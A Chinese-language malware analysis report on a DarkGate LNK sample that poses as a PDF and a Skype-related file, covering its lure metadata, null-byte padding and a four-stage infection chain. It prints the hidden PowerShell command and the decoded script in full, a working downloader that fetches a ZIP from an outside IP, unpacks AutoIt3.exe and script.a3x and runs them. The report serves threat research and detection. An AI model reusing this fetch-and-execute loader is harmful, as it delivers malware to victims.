# [sample] WinLNK_DarkGate_SkypeThreadHijack_APIpdf_d72062ec（DarkGate 伪造 PDF 文档与 Skype 域名视觉诱导 LNK 加载器：最小化窗口 PowerShell 同步展示诱饵 PDF 并投放 AutoIt 载荷）

* **攻击类型**：其他用户行为诱骗（Windows ShellLink 伪装诱饵投递与静默二阶段加载 / LNK-to-AutoIt Dropper） · 利用内嵌 `www.skype.com` 与 `.pdf` 的交付文件名及 `PDF Viewer` / `.\Document.pdf` 图标元数据实施视觉伪装，通过 `SW_SHOWMINNOACTIVE`（`ShowCommand=7`）最小化拉起 `cmd.exe` 与隐藏窗口 Base64 PowerShell，在打开远程诱饵 PDF 掩护的同时下载解压并执行 `AutoIt3.exe` 载荷
* **活跃时间与地区**：2024-12-15 首次捕获（原档案记录的 MalwareBazaar 收录时间；LNK 二进制内未嵌时间戳） · 面向企业即时通讯与办公协作终端（Windows 桌面环境） · 样本文件体积 `15,163` 字节（其中 ShellLink 有效结构 `2,851` 字节，尾部附加 `12,312` 字节零填充）；原档案未披露具体感染数量与涉案金额
* **涉事软件与样本**：
  * **交付文件名与平台**：原档案记录的 MalwareBazaar 收录交付文件名为 `API.pdf www.skype.com.lnk.d`（平台：Windows ShellLink `.lnk`；无假密码输入框或网页登录界面）
  * **伪装对象与视觉字段**：ShellLink 描述字段（`Description`）设为 `PDF Viewer`，图标路径（`IconLocation`）设为 `.\Document.pdf`（索引 `0`），工作目录为 `C:\Users\User\Desktop`，并关联诱饵文档名 `API.pdf`
  * **恶意家族**：`DarkGate`（归档元数据及 AutoIt3 + `.a3x` 加载链形态对应 DarkGate 家族；本地 LNK 字节本身仅承载投递与解压启动逻辑）
  * **外联与载荷端点（已去活）**：`hxxp://2[.]58[.]56[.]243/API[.]pdf`（诱饵 PDF 文档）；`hxxp://2[.]58[.]56[.]243/Vkf2s[.]zip`（二阶段压缩载荷，解压含 `AutoIt3.exe` 与 `script.a3x`）
  * **本地构建痕迹**：ShellLink `TrackerDataBlock` 记录构建主机名 `desktop-voi6bsn`，`PropertyStoreDataBlock` 含用户 SID `S-1-5-21-77993951-3691879315-3118939856-1001`
  * **SHA-256**：`d72062ecb4c77ae06a07013825542922045114e79c170948e6e71a2f9b8a4ecf`（归档包 SHA-256：`143f978e7292d6116707a8c604e854338e53c54c44c2d636a7a43f771bf4daa9`）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/DarkGate_d72062ecb4c7_d72062ecb4c77ae06a07013825542922045114e79c170948e6e71a2f9b8a4ecf.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/DarkGate_d72062ecb4c77ae0.lnk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：文档与协作域名视觉伪装及文件膨胀投递

* **行为序列与强迫交互**：
  1. 攻击者面向企业协作场景构造 Windows 快捷方式文件，在 MalwareBazaar 收录档案中其原始交付名记为 `API.pdf www.skype.com.lnk.d`，将 `.pdf` 与 `www.skype.com` 拼接在文件名主体中，利用 Windows 默认隐藏常见已知扩展名（`.lnk`）与即时通讯协作语境诱导接收者误判为接口说明文档或可信 Skype 相关文件（注：原档案提及的“劫持失陷合作方 Skype 对话上下文投递”属事件级归因背景，原始材料未附带即时通讯聊天记录原文）。
  2. 为增强资源管理器内的视觉与悬停可信度，样本在 ShellLink 元数据中将描述文本（`Name/Description`）设置为 `PDF Viewer`，将图标路径（`IconLocation`）设置为相对路径 `.\Document.pdf`。
  3. 样本在 `2,851` 字节标准 ShellLink 结构结束标志之后追加 `12,312` 字节纯 `0x00` 空填充，将整体体积拉升至 `15,163` 字节，用于贴近小型文件体积特征并扰动部分基于固定字节偏移或体积阈值的静态检测。
* **真实诱骗原话 / 界面文案**：

> **【ShellLink 可见文件名与属性悬停元数据】**
> * 原档案记录交付文件名：`"API.pdf www.skype.com.lnk.d"`（文件名中混入技术接口文档名 `API.pdf` 与可信域名 `www.skype.com`）
> * ShellLink 描述字段（`Name/Description`）：`"PDF Viewer"`（鼠标悬停提示或属性备注伪装为 PDF 阅读器）
> * ShellLink 图标字段（`IconLocation`）：`".\Document.pdf"`

#### 阶段 2：最小化窗口拉起系统命令行与隐藏 PowerShell 解码执行

* **行为序列与强迫交互**：
  1. 受害者双击快捷方式后，ShellLink 头部设定的窗口状态 `ShowCommand=7`（`SW_SHOWMINNOACTIVE`）生效，系统以最小化且不抢占当前活动窗口焦点的状态启动目标程序 `C:\Windows\System32\cmd.exe`（在 `IDList` 与 `LinkInfo` 中同时指向该系统路径，工作目录设为 `C:\Users\User\Desktop`）。
  2. `cmd.exe` 执行传入的命令行参数 `/c powershell -WindowStyle Hidden -Command ...`，直接隐藏 PowerShell 控制台窗口避免引起用户警觉。
  3. 内联命令调用 `[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String(...))` 在内存中解码一段 Base64 编码的 PowerShell 脚本，并通过管道传递给 `Invoke-Expression` 直接执行，全过程无中间 `.ps1` 文件落盘。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（此阶段为最小化后台命令调度，刻意隐藏终端交互窗口）。

#### 阶段 3：前置下载并打开诱饵 PDF 掩护真实 ZIP 载荷拉取

* **行为序列与强迫交互**：
  1. 解码后的内存 PowerShell 脚本首先通过 `[System.Environment]::GetFolderPath('ApplicationData')` 定位当前用户的 `%APPDATA%` 漫游应用数据目录。
  2. 脚本随即使用 `Invoke-WebRequest` 从 `hxxp://2[.]58[.]56[.]243/API[.]pdf` 下载诱饵文档至 `%APPDATA%\API.pdf`，并立即调用 `Start-Process -FilePath "$appdata\API.pdf"` 在前台打开该 PDF 文件，使受害者看到预期的文档内容从而认为双击操作正常完成。
  3. 在打开诱饵文档掩人耳目的同时，脚本继续向同一主机发起第二次请求，从 `hxxp://2[.]58[.]56[.]243/Vkf2s[.]zip` 静默下载二阶段压缩包并保存为 `%APPDATA%\Vkf2s.zip`。
* **真实诱骗原话 / 界面文案**：原文未披露诱饵 PDF 内部正文文本（本地实样未随附远程下载的 `API.pdf` 内容，仅在载荷脚本中保留诱饵文件名 `API.pdf`）。

#### 阶段 4：解压运行 `AutoIt3.exe` 与 `script.a3x` 投放后续恶意载荷

* **行为序列与强迫交互**：
  1. 完成 `Vkf2s.zip` 下载后，脚本加载 .NET 程序集 `System.IO.Compression.FileSystem`，调用 `[System.IO.Compression.ZipFile]::ExtractToDirectory($zipPath, $appdata)` 将压缩包内组件直接解压至 `%APPDATA%` 目录。
  2. 随后脚本执行 `Start-Process -FilePath "$appdata\AutoIt3.exe" -ArgumentList "$appdata\script.a3x"`，借助合法 AutoIt 解释器加载编译后的恶意脚本 `script.a3x`。
  3. 本阶段及整个 `.lnk` 文件内部均不含任何假密码输入框、钓鱼登录网页或系统权限提权对话框；后续窃密或远控行为完全由远端拉取的 `script.a3x` 载荷接管（远程 `Vkf2s.zip` 未随本单包样本归档）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **ShellLink（`.lnk`）二进制结构与填充规避实证**：
  * 全样本精确大小为 `15,163` 字节；头部 `LinkFlags = 0xf7`（启用 `HasLinkTargetIDList`、`HasLinkInfo`、`HasName`、`HasWorkingDir`、`HasArguments`、`HasIconLocation`、`IsUnicode`），`TargetFileSize = 245760`，`ShowCommand = 7`（`SW_SHOWMINNOACTIVE`），`IconIndex = 0`。
  * 有效结构截止于偏移 `2,847` 字节处的 `0x00000000` 终止标记（`2,851` 字节），后续 `12,312` 字节全部为 `0x00` 填充，属于典型的尾部零字节膨胀（Null-Byte Padding）样本。
  * 经静态解析，`Arguments` 携带隐藏 PowerShell 与 Base64 字符串，原始参数与解码后载荷如下：
```powershell
# LNK 原始 Arguments
/c powershell -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String('JGFwcGRhdGEgPSBbU3lzdGVtLkVudmlyb25tZW50XTo6R2V0Rm9sZGVyUGF0aCgnQXBwbGljYXRpb25EYXRhJyk7...')) | Invoke-Expression"

# Base64 解码后完整二阶段下载执行脚本（外链已做去活说明）
$appdata = [System.Environment]::GetFolderPath('ApplicationData')
$decoyUrl = 'http://2.58.56.243/API.pdf'
$decoyPath = "$appdata\API.pdf"
Invoke-WebRequest -Uri $decoyUrl -OutFile $decoyPath
Start-Process -FilePath $decoyPath
$url = 'http://2.58.56.243/Vkf2s.zip'
$zipPath = "$appdata\Vkf2s.zip"
Invoke-WebRequest -Uri $url -OutFile $zipPath
Add-Type -AssemblyName System.IO.Compression.FileSystem
[System.IO.Compression.ZipFile]::ExtractToDirectory($zipPath, $appdata)
$autoitPath = "$appdata\AutoIt3.exe"
$scriptPath = "$appdata\script.a3x"
Start-Process -FilePath $autoitPath -ArgumentList $scriptPath
```
* **旧档案勘误核验说明**：
  * 原旧档案曾标注本样本与匈牙利变体共享 `154[.]216[.]16[.]83` 基础设施，经直接解码本样本 `.lnk` 内嵌 Base64 字节核实，实际硬编码下载主机为 `hxxp://2[.]58[.]56[.]243`（`/API.pdf` 与 `/Vkf2s.zip`），未见 `154[.]216[.]16[.]83`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案基于本地归档实样二进制静态逆向与原样本档案整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/d72062ecb4c77ae06a07013825542922045114e79c170948e6e71a2f9b8a4ecf/](https://bazaar.abuse.ch/sample/d72062ecb4c77ae06a07013825542922045114e79c170948e6e71a2f9b8a4ecf/)（来源池：`MalwareBazaar_Live_2026`；原始交付名记录 `API.pdf www.skype.com.lnk.d`；归档 SHA-256：`143f978e7292d6116707a8c604e854338e53c54c44c2d636a7a43f771bf4daa9`）
  * **SHA-256**：`d72062ecb4c77ae06a07013825542922045114e79c170948e6e71a2f9b8a4ecf`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/DarkGate_d72062ecb4c7_d72062ecb4c77ae06a07013825542922045114e79c170948e6e71a2f9b8a4ecf.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/DarkGate_d72062ecb4c77ae0.lnk`
  * **关联本地历史归档路径**：[d72062ecb4c77ae06a07013825542922045114e79c170948e6e71a2f9b8a4ecf.lnk](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d72062ecb4c77ae0/d72062ecb4c77ae06a07013825542922045114e79c170948e6e71a2f9b8a4ecf.lnk)；[d72062ecb4c77ae06a07013825542922045114e79c170948e6e71a2f9b8a4ecf.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/d72062ecb4c77ae06a07013825542922045114e79c170948e6e71a2f9b8a4ecf.zip)（解压密码：`infected`）
